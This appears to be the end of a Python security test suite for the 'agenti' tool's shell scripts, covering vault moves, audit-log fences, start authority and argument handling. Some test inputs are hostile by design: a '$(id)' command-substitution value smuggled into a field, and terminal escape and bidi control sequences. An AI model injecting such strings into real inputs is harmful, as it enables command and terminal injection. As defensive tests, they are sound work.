    _rc = subprocess.run(["bash", "-c", _ref + '\nrefused "$1"', "t", _out]).returncode
    check(f"a probe counts as refused only for what it asked: {_out[:44]!r}", _rc == 0, _want == 0)
check("every privilege probe goes through refused (none matches a bare REFUSING)",
      'grep -q "REFUSING" <<<"$out"' in _VER, False)
_san = re.search(r'if (tr .*?grep -qxF "DNS:\$HOSTNAME"); then', _VER).group(1)
for _sans, _want in (("DNS:a.example.com, IP Address:10.0.0.1", True),
                     ("DNS:a.example.community", False), ("DNS:aXexample.com", False)):
    _rc = subprocess.run(["bash", "-c", f'HOSTNAME=a.example.com; sans="$1"; {_san}', "t", _sans]).returncode
    check(f"the certificate check matches a whole SAN entry: {_sans!r}", _rc == 0, _want)
check("a plain key file is looked for in the key tiers only (never a run's slot)",
      ('find "$AGENTI_ROOT" -name secrets.env' in _VER,
       'find "$DATA" -name secrets.env' in (HERE / "vault.sh").read_text()), (False, False))

print("\n=== vault enable deletes the original only after a full content check ===")
_VAULT = (HERE / "vault.sh").read_text()
_st = "\n".join(re.search(rf"^{n}\(\) \{{.*?^\}}", _VAULT, re.M | re.S).group(0)
                for n in ("_tree_manifest", "same_tree"))
_vt = Path(tempfile.mkdtemp())
(_vt / "a" / "sub").mkdir(parents=True)
(_vt / "a" / "sub" / "f").write_text("hi\n")
(_vt / "a" / "sub" / "l").symlink_to("f")
(_vt / "b").mkdir()
subprocess.run(["cp", "-a", f"{_vt}/a/.", f"{_vt}/b/"], check=True)


def _same():
    return subprocess.run(["bash", "-c", "set -euo pipefail\n" + _st + '\nsame_tree "$1" "$2"', "t",
                           str(_vt / "a"), str(_vt / "b")], capture_output=True, text=True).returncode == 0


check("an exact copy passes", _same(), True)
(_vt / "b" / "sub" / "f").write_text("hX\n")             # same size, other contents
os.utime(_vt / "b" / "sub" / "f", ns=((_vt / "a" / "sub" / "f").stat().st_atime_ns,
                                     (_vt / "a" / "sub" / "f").stat().st_mtime_ns))
check("a file with other contents (same name, size and time) fails", _same(), False)
(_vt / "b" / "sub" / "f").write_text("hi\n")
os.chmod(_vt / "b" / "sub" / "f", 0o600)
check("a file with another mode fails", _same(), False)

print("\n=== audit run 2: every root entry-point script keeps Python off the caller's folder ===")
for _sc in ("verify.sh", "configure.sh", "deploy.sh", "vault.sh", "set-secret.sh", "../packaging/install-tree.sh"):
    _t = (HERE / _sc).read_text()
    _first_py = min((i for i in (_t.find("python3 -"), _t.find("python3 \""), _t.find("PY=")) if i >= 0), default=len(_t))
    check(f"{_sc} exports PYTHONSAFEPATH=1 and PYTHONPATH before any Python",
          ("export PYTHONSAFEPATH=1" in _t and "export PYTHONPATH=" in _t
           and _t.index("export PYTHONSAFEPATH=1") < _first_py), True)

print("\n=== audit run 4: private text from the web, and who a record names ===")
_put_back = CLI[CLI.index("if _from_api; then\n    ARGS=()"):CLI.index("ARGS=()\nwhile [[ $# -gt 0 ]]")]
_txt = ('_from_api() { [[ "$SUDO_USER" == agenti-api ]]; }\n' + _put_back
        + '\nprintf "[%s]" "$@"; echo; env | grep -c AGENTI_TXT; true')
_words = ["t", "team", "x", "start", "--role", "@txt:AGENTI_TXT_1", "--reason=@txt:AGENTI_TXT_2", "@txt:AGENTI_TXT_3 "]
_tenv = {**os.environ, "SUDO_USER": "agenti-api", "AGENTI_TXT_1": "enum=a 'b' $(id) *", "AGENTI_TXT_2": "no\ttabs"}
check("the CLI puts the text back exactly, and clears it from the environment of what it runs",
      subprocess.run(["bash", "-euc", _txt, *_words], capture_output=True, text=True, env=_tenv).stdout,
      "[team][x][start][--role][enum=a 'b' $(id) *][--reason=no\ttabs][@txt:AGENTI_TXT_3 ]\n0\n")
_out = subprocess.run(["bash", "-euc", _txt, *_words], capture_output=True, text=True, env={**_tenv, "SUDO_USER": "kali"}).stdout
check("...only for the web", "[@txt:AGENTI_TXT_1]" in _out, True)
_who = ('_from_api() { [[ "$SUDO_USER" == agenti-api ]]; }; invoking_user() { printf %s "$SUDO_USER"; }\n'
        + func("acting_user") + "\nacting_user")
check("a record that names nobody gets the signed-in person, never the service account",
      [subprocess.run(["bash", "-euc", _who], capture_output=True, text=True, env={**os.environ, **e}).stdout for e in (
          {"SUDO_USER": "agenti-api", "AGENTI_CALLER": "alice"}, {"SUDO_USER": "kali", "AGENTI_CALLER": "mallory"},
          {"SUDO_USER": "agenti-api"})], ["alice", "kali", "agenti-api"])
_ch = Path(tempfile.mkdtemp()) / "x.channel.jsonl"
_ch.touch()
subprocess.run([sys.executable, str(HERE / "run_records.py"), "kickoff", f"--channel={_ch}", "--author=alice", "--via=api", "--team=x"],
               input="enum\tthe VPN; ask first\t10.0.0.5\t/none\0research\t\tacme.example\t/none\0", text=True, check=True)
_k = json.loads(_ch.read_text().splitlines()[-1])
check("a team's kickoff reads each member's focus from stdin", (_k["roster"], _k["details"]["enum"]["target"]),
      ({"enum": "the VPN; ask first", "research": ""}, "10.0.0.5"))
check("no command line carries a focus or a reason", [ln for ln in CLI.splitlines()
                                                      if "python3" in ln and ("--reason" in ln or "roster_items" in ln)], [])

print("\n=== audit run 4: what a run wrote cannot draw on root's terminal ===")
from cli_text import inert_doc  # noqa: E402
_evil = "# Report\n\tok\x1b[2J\x07\x9b31m\u202e end\n"
check("line breaks and tabs stay, every other control is written out", inert_doc(_evil), "# Report\n\tok\\x1b[2J\\x07\\u009b31m\\u202e end\n")
_ft = f'lib_dir() {{ printf %s "{HERE}"; }}\n' + func("_for_terminal") + '\nprintf "%s" "$1" | _for_terminal'
check("a redirected copy is exact", subprocess.run(["bash", "-c", _ft, "t", _evil], capture_output=True).stdout.decode(), _evil)
import pty  # noqa: E402
_m, _s = pty.openpty()
subprocess.run(["bash", "-c", _ft, "t", _evil], stdout=_s)
check("...a terminal gets the inert one", b"\x1b" in os.read(_m, 4096), False)
check("report, evidence and audit go through it", [func(f).count("| _for_terminal") for f in ("cmd_report", "cmd_evidence", "cmd_audit")], [1, 1, 1])
check("a fresh start forgets how far the slot's last run had read", 'rm -rf -- "$dir/state/inbox-consumed"' in func("cmd_start"), True)

print("\n=== audit run 2: a resume is held to the same start checks ===")
_org = Path(tempfile.mkdtemp())
(_org / "approval.json").write_text('{"approved_by": "alice"}')
(_org / "iam.py").write_text('import json\ndef _main():\n    print(json.dumps({"require-separate-approver": "on"}))\n    return 0\n')
_asa = (f'invoking_user() {{ printf "%s" "${{SUDO_USER:-root}}"; }}; org_dir() {{ printf %s "{_org}"; }}\n'
        f'IAM_PY="{_org}/iam.py"; _iam_can() {{ [[ "$1" != nostart ]]; }}\n' + IAM_LAUNCHER
        + func("_assert_start_authority") + '\n_assert_start_authority "$1" enum resuming; echo PASSED')
for who, user, want in (("alice", "root", "DIE"), ("bob", "root", "PASSED"), ("nostart", "agenti-api", "DIE"),
                        ("bob", "agenti-api", "PASSED")):
    out = subprocess.run(["bash", "-c", PRELUDE + _asa, "t", who], capture_output=True, text=True,
                         env={**os.environ, "SUDO_USER": user}).stdout
    check(f"resume by {who} (via {user}): {want}", "DIE:" in out if want == "DIE" else "PASSED" in out, True)
# Fails closed: an unreadable policy or approval refuses instead of reading as "off".
(_org / "iam.py").write_text('def _main():\n    return 1\n')
out = subprocess.run(["bash", "-c", PRELUDE + _asa, "t", "bob"], capture_output=True, text=True).stdout
check("the policy cannot be read: the start is refused, naming the check", "policy could not be read" in out, True)
(_org / "iam.py").write_text('import json\ndef _main():\n    print(json.dumps({"require-separate-approver": "on"}))\n    return 0\n')
(_org / "approval.json").write_text('{"approved_by": ')
out = subprocess.run(["bash", "-c", PRELUDE + _asa, "t", "bob"], capture_output=True, text=True).stdout
check("the policy is on and the approval cannot be read: refused", "approval record" in out, True)
(_org / "approval.json").write_text('{"approved_by": "alice"}')
_res = func("cmd_resume")
check("cmd_resume checks authority before it thaws or starts anything",
      _res.index("_assert_start_authority") < min(_res.index("systemctl thaw"), _res.index("systemctl start")), True)
check("cmd_start uses the same helper", "_assert_start_authority \"$launched_by\"" in func("cmd_start"), True)
check("start records how it was launched from sudo, never a caller's --launched-via",
      ('launched_via="$(_via)"' in func("cmd_start"), "--launched-via)" in func("cmd_start")), (True, False))

print("\n=== audit run 2: logs shows only this slot's own lifetime ===")
_ls = Path(tempfile.mkdtemp()); (_ls / "run-created").write_text("1792800000\n")
_lg = (f'agent_dir() {{ printf %s "{_ls}"; }}\n' + func("require_int") + "\n"
       + func("cmd_logs").replace("exec journalctl", "journalctl") + '\ncmd_logs enum "$@"')
check("journalctl starts at the slot's creation", bash(_lg).strip(),
      "JOURNALCTL [-u] [agenti-enum-instance@x.service] [--since] [@1792800000] [-n] [100] [--no-pager]")
check("logs needs the slot to exist now (a renamed user's slots moved away)",
      bool(re.search(r"^logs\s+slot\s+yes\s+yes\s+no\s+cmd_logs$", CLI, re.M)), True)

print("\n=== one JSON-aware argparse class for iam, engagement and new_agent ===")
def _parse_error(extra_argv, **cls_attrs):
    code = ("import sys, cli_text\n"
            "class P(cli_text.JsonAwareArgumentParser):\n"
            + "".join(f"    {k} = {v!r}\n" for k, v in cls_attrs.items())
            + "    pass\n"
            "p = P(allow_abbrev=False); p.add_argument('--x', type=int)\n"
            "p.parse_args(['--x', 'no'])\n")
    r = subprocess.run([sys.executable, "-c", code, *extra_argv], capture_output=True, text=True, cwd=str(HERE))
    return r.returncode, r.stdout.strip()[:60], bool(r.stderr)
_j, _o, _e = _parse_error(["--json"])
check("under --json a parse error is one JSON object on stdout", (_j, _o.startswith('{"error": "argument --x'), _e), (2, True, False))
_j, _o, _e = _parse_error([])
check("without --json it is argparse's own usage on stderr", (_j, _o, _e), (2, "", True))
_j, _o, _e = _parse_error([], always_json=True, ok_field=True, prefix="invalid arguments: ")
check("a store that is always JSON says so, with its ok field and prefix",
      (_j, _o.startswith('{"ok": false, "error": "invalid arguments: argument --x')), (2, True))

print("\n=== the per-agent verb table: every row has a function, and every verb the web tier may run has a row ===")
_rows = re.findall(r"^([a-z][a-z-]*)\s+(none|agent|slot|master)\s+(yes|no)\s+(yes|no|ack)\s+(yes|no)\s+(cmd_\w+)$", CLI, re.M)
_defined = set(re.findall(r"^(cmd_\w+)\(\) \{", CLI, re.M))
check("the table has its 43 rows, each a unique verb", (len(_rows), len({r[0] for r in _rows})), (43, 43))
check("every row's function exists", sorted({r[5] for r in _rows} - _defined), [])
sys.path.insert(0, str(HERE))
import api_bridge as _ab  # noqa: E402
check("every verb api_bridge allows an agent is in the table", sorted(set(_ab.AGENT_VERBS) - {r[0] for r in _rows}), [])
check("a verb that needs the run folder to exist also resolves a run slot",
      sorted(r[0] for r in _rows if r[1] == "slot" and r[2] != "yes"), [])

# Audit run 3, F59: a run's audit.log is append-only from every start; every
# path that deletes a run folder clears the attribute first (or it stops half way).
_fences = CLI[CLI.index("prepare_run_fences() {"):]
_fences = _fences[:_fences.index("\n}\n")]
check("F59: every start/resume makes the audit log append-only", "ensure_audit_append_only" in _fences, True)
check("...and refuses to start when it cannot (chattr +a ... || die)",
      bool(re.search(r'chattr \+a "\$f" 2>/dev/null \|\| die', CLI)), True)
check("...a run, an agent and a team are removed by retention.py, which archives first and clears it (audit run 4)",
      ["retention.py" in func(f) for f in ("cmd_copy_remove", "cmd_team_delete")] + ['remove-runs --agent "$b_name"' in CLI,
       '["chattr", "-R", "-a"' in (HERE / "retention.py").read_text()], [True] * 4)
check("the sweep visits every run folder on disk, of an agent no longer installed too",
      'for base in "$(org_dir)"/*/instances' in func("cmd_retention_sweep") and "list_agents" not in func("cmd_retention_sweep"), True)
check("...and so does the 30-day sweep before it deletes an archived run",
      '["chattr", "-R", "-a", str(slot)]' in (HERE / "retention.py").read_text(), True)

# Audit run 3, F69/N14: vault operations are serialized, writers wait while data
# moves, and every bulk delete of the data tree clears the append-only files.
_VAULT = (HERE / "vault.sh").read_text()
_POSTRM = (HERE.parent / "packaging" / "debian" / "agenti" / "postrm").read_text()
check("F69: enable, disable, unlock and lock take one exclusive lock",
      ("case \"$verb\" in enable|disable|unlock|lock) take_vault_lock ;; esac" in _VAULT, "flock -n 9" in _VAULT),
      (True, True))
_t = tempfile.NamedTemporaryFile(delete=False); _t.close()
_ready = subprocess.run(["bash", "-c", f'source "{HERE}/paths.sh"; agenti_data_ready && echo READY || echo WAIT'],
                        capture_output=True, text=True,
                        env={**os.environ, "AGENTI_VAULT_MOVING": _t.name, "AGENTI_ETC": "/nonexistent",
                             "AGENTI_ROOT": "/tmp"}).stdout.strip()
os.unlink(_t.name)
check("...while data moves, the data root reads as not ready (starts and writes wait)", _ready, "WAIT")
check("...and runs are checked again after that marker is set",
      _VAULT.count("begin_moving\n    no_active_runs") + _VAULT.count("begin_moving\n    ( no_active_runs )"), 2)
_mv = Path(tempfile.mkdtemp())
(_mv / "moving").touch()
for _name, _snip in (("require_data", func("_not_while_moving") + "\n" + func("require_data") + "\nrequire_data"),
                     ("ensure_vault", func("_not_while_moving") + "\n" + func("require_data") + "\n" + func("ensure_vault") + "\nensure_vault")):
    _o = subprocess.run(["bash", "-c", PRELUDE + 'die_code() { echo "DIE: $2"; exit 3; }; agenti_vault_enabled() { return 1; }; agenti_data_ready() { return 0; }\n'
                         + _snip + "; echo WENT ON"], capture_output=True, text=True,
                        env={**os.environ, "AGENTI_VAULT_MOVING": str(_mv / "moving"), "AGENTI_ROOT": "/tmp"}).stdout
    check(f"{_name}: waits while data moves, also before the vault counts as on (audit run 4)", ("being moved" in _o, "WENT ON" in _o), (True, False))
import paths as _paths  # noqa: E402
import iam as _iamv  # noqa: E402
os.environ["AGENTI_VAULT_MOVING"] = str(_mv / "moving")
try:
    _iamv._require_data_mounted("moved"); _o = "went on"
except _iamv.IAMError as e:
    _o = str(e)
os.environ["AGENTI_VAULT_MOVING"] = "/nonexistent"
check("...and so do renaming and deleting a user", ("being moved" in _o, _paths.data_moving()), (True, False))
check("...storing a key, and an upgrade's data step", ['-e "$AGENTI_VAULT_MOVING"' in (HERE / f).read_text() for f in ("set-secret.sh", "configure.sh")],
      [True, True])


def _vfunc(name):
    return re.search(rf"^{re.escape(name)}\(\) \{{.*?^\}}", _VAULT, re.M | re.S).group(0)


_stage = _mv / "data.plain"
for _mounted, _left, _word in ((True, False, "untouched"), (False, True, "UNENCRYPTED")):
    _stage.mkdir(exist_ok=True); (_stage / "x").write_text("plain"); (_mv / "moving").touch()
    _r = subprocess.run(["bash", "-c", f'set -euo pipefail\nwarn() {{ echo "$*"; }}; is_mounted() {{ {"true" if _mounted else "false"}; }}\n'
                         + _vfunc("_disable_cleanup") + '\ntrap _disable_cleanup EXIT; trap "exit 130" INT TERM HUP; _D_STAGE="$1"; kill -INT $$; sleep 5', "t", str(_stage)],
                        capture_output=True, text=True, env={**os.environ, "AGENTI_VAULT_MOVING": str(_mv / "moving")})
    check(f"vault disable interrupted, vault {'still' if _mounted else 'no longer'} mounted: the plain copy is {'removed' if not _left else 'named'}",
          (_stage.exists(), _word in _r.stderr, (_mv / "moving").exists()), (_left, True, False))
(_mv / "d").mkdir(); (_mv / "d" / "f").write_text("a"); time.sleep(1.1); (_mv / "m2").touch()
_nw = ["bash", "-c", 'no_active_runs() { :; }\n' + _vfunc("nothing_written") + '\nnothing_written && echo same || echo changed', "t"]
_ev = {**os.environ, "DATA": str(_mv / "d"), "AGENTI_VAULT_MOVING": str(_mv / "m2")}
_one = subprocess.run(_nw, capture_output=True, text=True, env=_ev).stdout.strip()
time.sleep(1.1); (_mv / "d" / "g").write_text("late")
check("a write that lands during the copy stops the move", (_one, subprocess.run(_nw, capture_output=True, text=True, env=_ev).stdout.strip()), ("same", "changed"))
check("N14: vault enable clears the append-only files before deleting the plaintext original, and checks it",
      ('chattr -R -a "${DATA:?}.pre-vault"' in _VAULT, 'if [[ -e "${DATA:?}.pre-vault" ]]' in _VAULT), (True, True))
check("...the copies get the attribute back (cp -a drops it)", _VAULT.count("agenti_reapply_append_only"), 2)
check("...and a purge clears it before deleting, and checks", ('chattr -R -a "$STATE"' in _POSTRM,
      'if [ -e "$STATE" ]' in _POSTRM), (True, True))

print(f"\n{PASS} passed, {FAIL} failed")
sys.exit(1 if FAIL else 0)
